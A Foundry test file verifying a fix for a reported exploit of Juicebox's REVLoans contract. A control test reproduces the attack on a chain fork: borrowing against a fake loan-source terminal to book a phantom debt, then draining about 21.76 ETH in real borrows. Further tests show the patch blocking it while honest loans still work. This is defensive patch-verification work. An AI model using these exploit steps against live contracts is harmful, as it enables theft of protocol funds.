// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import {
    FakeLoanSourceTerminal,
    REVLoanSource,
    JBPermissionsData,
    IJBMultiTerminal,
    IJBPermissions
} from "./JuiceboxREVLoans_exp.sol";

// Patch verification for the Juicebox REVLoans (Apr 2026) exploit.
//
// The fix (patch/fix.diff): borrowFrom() reverts with REVLoans_InvalidTerminal unless
// DIRECTORY.isTerminalOf(revnetId, source.terminal). This is the check Juicebox added to
// REVLoans in revnet-core-v6 (commit 3447c87, audit finding H-1), applied to the verified
// v5 source. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings,
// immutables carried over; it is built by crypto-training's scripts/build-poc-patch.mjs
// and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-04-JuiceboxREVLoans_exp --match-path test/JuiceboxREVLoans_patch.sol -vv

interface IREVLoansFull {
    function borrowFrom(
        uint256 revnetId,
        REVLoanSource calldata source,
        uint256 minBorrowAmount,
        uint256 collateralCount,
        address payable beneficiary,
        uint256 prepaidFeePercent
    ) external returns (uint256 loanId);

    function totalBorrowedFrom(uint256 revnetId, address terminal, address token) external view returns (uint256);
    function isLoanSourceOf(uint256 revnetId, address terminal, address token) external view returns (bool);
    function numberOfLoansFor(uint256 revnetId) external view returns (uint256);
    function totalCollateralOf(uint256 revnetId) external view returns (uint256);
    function borrowableAmountFrom(
        uint256 revnetId,
        uint256 collateral,
        uint256 decimals,
        uint256 currency
    ) external view returns (uint256);
    function ownerOf(uint256 tokenId) external view returns (address);
}

interface IJBDirectoryView {
    function isTerminalOf(uint256 projectId, address terminal) external view returns (bool);
}

error REVLoans_InvalidTerminal(address terminal, uint256 revnetId);

contract JuiceboxREVLoansPatchTest is Test {
    address constant ATTACKER = 0x23245F620d1e910ad76e6B6De4f8284A53C9Ad2d;
    address constant REV_LOANS = 0x1880D832aa283d05b8eAB68877717E25FbD550Bb;
    address constant JB_MULTI_TERMINAL = 0x2dB6d704058E552DeFE415753465df8dF0361846;
    address constant JB_PERMISSIONS = 0x04fD6913d6c32D8C216e153a43C04b1857a7793d;
    address constant JB_DIRECTORY = 0x0061E516886A0540F63157f112C0588eE0651dCF;
    address constant NATIVE_TOKEN = 0x000000000000000000000000000000000000EEEe;

    uint256 constant REVNET_ID = 3;
    uint256 constant PREPAID_FEE_PERCENT = 25;
    uint32 constant ETH_CURRENCY = 61_166;
    uint8 constant BURN_PERMISSION_ID = 10;

    // The PoC's numbers (test/JuiceboxREVLoans_exp.sol).
    uint256 constant SEED = 1 ether;
    uint256 constant PROJECT_TOKEN_PAYMENT = 0.0001 ether;
    uint256 constant FAKE_SOURCE_COLLATERAL = 22_903_320_800_000_000;
    uint256 constant NATIVE_COLLATERAL = 65_301_882_816_341;

    string constant PATCHED_RUNTIME = "patch/runtime/0x1880d832aa283d05b8eab68877717e25fbd550bb.hex";

    IREVLoansFull constant loans = IREVLoansFull(REV_LOANS);
    IJBMultiTerminal constant terminal = IJBMultiTerminal(JB_MULTI_TERMINAL);
    IJBPermissions constant permissions = IJBPermissions(JB_PERMISSIONS);

    FakeLoanSourceTerminal fakeSource;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 24_917_718);
        // anvil_state.json stores the code-less accounts it captured as a one-byte `0x00`
        // (STOP) contract instead of empty code (the Playground bundle has them empty). That
        // makes JBBuybackHook treat its unused revnet-#3 pool address as a live pool and
        // revert in pay(). Restore the real, empty code of those accounts.
        vm.etch(0xF00Bf4259Bd1f3Bb5c9AdD554d755F1f10D4542B, ""); // JBBuybackHook pool slot (no code)
        vm.etch(0x2e4b223b476797E0Af6b1eA1591B23482898496C, ""); // JBBuybackHook entry (no code)
        vm.etch(ATTACKER, ""); // attacker EOA
        // The fork state already holds code at this contract's first CREATE address (the PoC's
        // own fake source was captured in anvil_state.json), so deploy with CREATE2.
        fakeSource = new FakeLoanSourceTerminal{salt: keccak256("REVLoans patch test")}();
        vm.label(ATTACKER, "Attacker");
        vm.label(REV_LOANS, "REVLoans");
        vm.label(JB_MULTI_TERMINAL, "JBMultiTerminal");
        vm.label(JB_PERMISSIONS, "JBPermissions");
        vm.label(JB_DIRECTORY, "JBDirectory");
        vm.label(address(fakeSource), "FakeLoanSource");
    }

    function _applyPatch() internal {
        vm.etch(REV_LOANS, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Steps 1-2 of the PoC: buy a sliver of revnet #3 tokens and let REVLoans burn them.
    function _buyCollateral(address who, uint256 payment) internal returns (uint256 tokens) {
        vm.startPrank(who);
        tokens = terminal.pay{value: payment}({
            projectId: REVNET_ID,
            token: NATIVE_TOKEN,
            amount: payment,
            beneficiary: who,
            minReturnedTokens: 0,
            memo: "",
            metadata: ""
        });
        uint8[] memory permissionIds = new uint8[](1);
        permissionIds[0] = BURN_PERMISSION_ID;
        permissions.setPermissionsFor({
            account: who,
            permissionsData: JBPermissionsData({
                operator: REV_LOANS, projectId: uint64(REVNET_ID), permissionIds: permissionIds
            })
        });
        vm.stopPrank();
    }

    function _borrowFake() internal {
        vm.prank(ATTACKER);
        loans.borrowFrom({
            revnetId: REVNET_ID,
            source: REVLoanSource({token: address(fakeSource), terminal: address(fakeSource)}),
            minBorrowAmount: 0,
            collateralCount: FAKE_SOURCE_COLLATERAL,
            beneficiary: payable(ATTACKER),
            prepaidFeePercent: PREPAID_FEE_PERCENT
        });
    }

    function _borrowNative() internal {
        vm.prank(ATTACKER);
        loans.borrowFrom({
            revnetId: REVNET_ID,
            source: REVLoanSource({token: NATIVE_TOKEN, terminal: JB_MULTI_TERMINAL}),
            minBorrowAmount: 0,
            collateralCount: NATIVE_COLLATERAL,
            beneficiary: payable(ATTACKER),
            prepaidFeePercent: PREPAID_FEE_PERCENT
        });
    }

    /// Control: the unpatched REVLoans books the phantom borrow and pays out ~21.76 ETH.
    function test_vulnerable_exploitDrainsTreasury() public {
        vm.deal(ATTACKER, SEED);
        uint256 terminalBefore = JB_MULTI_TERMINAL.balance;
        _buyCollateral(ATTACKER, PROJECT_TOKEN_PAYMENT);
        _borrowFake();
        uint256 phantom = loans.totalBorrowedFrom(REVNET_ID, address(fakeSource), address(fakeSource));
        _borrowNative();

        uint256 profit = ATTACKER.balance - SEED;
        emit log_named_uint("vulnerable: phantom totalBorrowedFrom (fake source)", phantom);
        emit log_named_decimal_uint("vulnerable: attacker profit (ETH)", profit, 18);
        emit log_named_decimal_uint("vulnerable: JBMultiTerminal lost (ETH)", terminalBefore - JB_MULTI_TERMINAL.balance, 18);
        assertGt(phantom, 0, "fake source registered");
        assertGt(profit, 21 ether, "vulnerable REVLoans should be drained");
    }

    /// The patched REVLoans: the fake source is rejected, nothing is booked, and the same
    /// follow-up native borrow only gets the collateral's honest value.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        vm.deal(ATTACKER, SEED);
        uint256 terminalBefore = JB_MULTI_TERMINAL.balance;
        uint256 loansBefore = loans.numberOfLoansFor(REVNET_ID);
        _buyCollateral(ATTACKER, PROJECT_TOKEN_PAYMENT);

        vm.expectRevert(abi.encodeWithSelector(REVLoans_InvalidTerminal.selector, address(fakeSource), REVNET_ID));
        _borrowFake();

        assertEq(loans.totalBorrowedFrom(REVNET_ID, address(fakeSource), address(fakeSource)), 0, "no phantom borrow");
        assertFalse(loans.isLoanSourceOf(REVNET_ID, address(fakeSource), address(fakeSource)), "fake source not registered");
        assertEq(loans.numberOfLoansFor(REVNET_ID), loansBefore, "no loan opened");

        // Step 4 of the PoC still runs against the genuine source, now without the phantom borrow.
        uint256 attackerBeforeBorrow = ATTACKER.balance;
        _borrowNative();
        uint256 received = ATTACKER.balance - attackerBeforeBorrow;

        emit log_named_uint("patched: wei received for the 6.5e-5 collateral", received);
        emit log_named_decimal_uint("patched: attacker balance (ETH, seed 1)", ATTACKER.balance, 18);
        emit log_named_decimal_uint("patched: JBMultiTerminal balance before (ETH)", terminalBefore, 18);
        emit log_named_decimal_uint("patched: JBMultiTerminal balance after (ETH)", JB_MULTI_TERMINAL.balance, 18);
        assertLt(ATTACKER.balance, SEED, "attacker must not profit");
        assertLt(received, 0.0001 ether, "tiny collateral only borrows its honest value");
        // The terminal keeps the 0.0001 ETH payment, minus the dust borrowed against the collateral.
        assertGe(JB_MULTI_TERMINAL.balance, terminalBefore, "treasury not drained");
    }

    /// An honest borrow against the genuine JBMultiTerminal (alice pays 1 ETH into revnet #3
    /// and borrows against all the tokens she got). Returns the quote and what she received.
    function _honestBorrow() internal returns (uint256 tokens, uint256 quote, uint256 received) {
        address alice = makeAddr("alice");
        vm.deal(alice, 2 ether);
        tokens = _buyCollateral(alice, 1 ether);

        quote = loans.borrowableAmountFrom(REVNET_ID, tokens, 18, ETH_CURRENCY);
        uint256 bookedBefore = loans.totalBorrowedFrom(REVNET_ID, JB_MULTI_TERMINAL, NATIVE_TOKEN);
        uint256 collateralBefore = loans.totalCollateralOf(REVNET_ID);
        uint256 aliceBefore = alice.balance;

        vm.prank(alice);
        uint256 loanId = loans.borrowFrom({
            revnetId: REVNET_ID,
            source: REVLoanSource({token: NATIVE_TOKEN, terminal: JB_MULTI_TERMINAL}),
            minBorrowAmount: quote,
            collateralCount: tokens,
            beneficiary: payable(alice),
            prepaidFeePercent: PREPAID_FEE_PERCENT
        });
        received = alice.balance - aliceBefore;

        assertGt(quote, 0, "collateral has value");
        assertEq(loans.ownerOf(loanId), alice, "loan NFT minted to alice");
        assertEq(
            loans.totalBorrowedFrom(REVNET_ID, JB_MULTI_TERMINAL, NATIVE_TOKEN) - bookedBefore, quote, "loan booked"
        );
        assertEq(loans.totalCollateralOf(REVNET_ID) - collateralBefore, tokens, "collateral recorded");
        assertGt(received, 0, "borrower paid out");
        assertLt(received, quote, "upfront fees taken");
    }

    /// The patch keeps loans working: an honest borrow through the genuine terminal passes the
    /// new check and gives exactly what the original REVLoans gives for the same borrow.
    function test_patched_honestBorrowStillWorks() public {
        assertTrue(IJBDirectoryView(JB_DIRECTORY).isTerminalOf(REVNET_ID, JB_MULTI_TERMINAL), "genuine terminal listed");

        uint256 snap = vm.snapshotState();
        (uint256 tokensOrig, uint256 quoteOrig, uint256 receivedOrig) = _honestBorrow();
        vm.revertToState(snap);

        _applyPatch();
        (uint256 tokens, uint256 quote, uint256 received) = _honestBorrow();

        emit log_named_uint("honest: collateral tokens", tokens);
        emit log_named_decimal_uint("honest: quoted borrowable (ETH)", quote, 18);
        emit log_named_decimal_uint("honest: received after upfront fees, patched (ETH)", received, 18);
        emit log_named_decimal_uint("honest: received after upfront fees, original (ETH)", receivedOrig, 18);
        assertEq(tokens, tokensOrig, "same collateral");
        assertEq(quote, quoteOrig, "same borrowable amount");
        assertEq(received, receivedOrig, "same payout as the original REVLoans");
    }
}
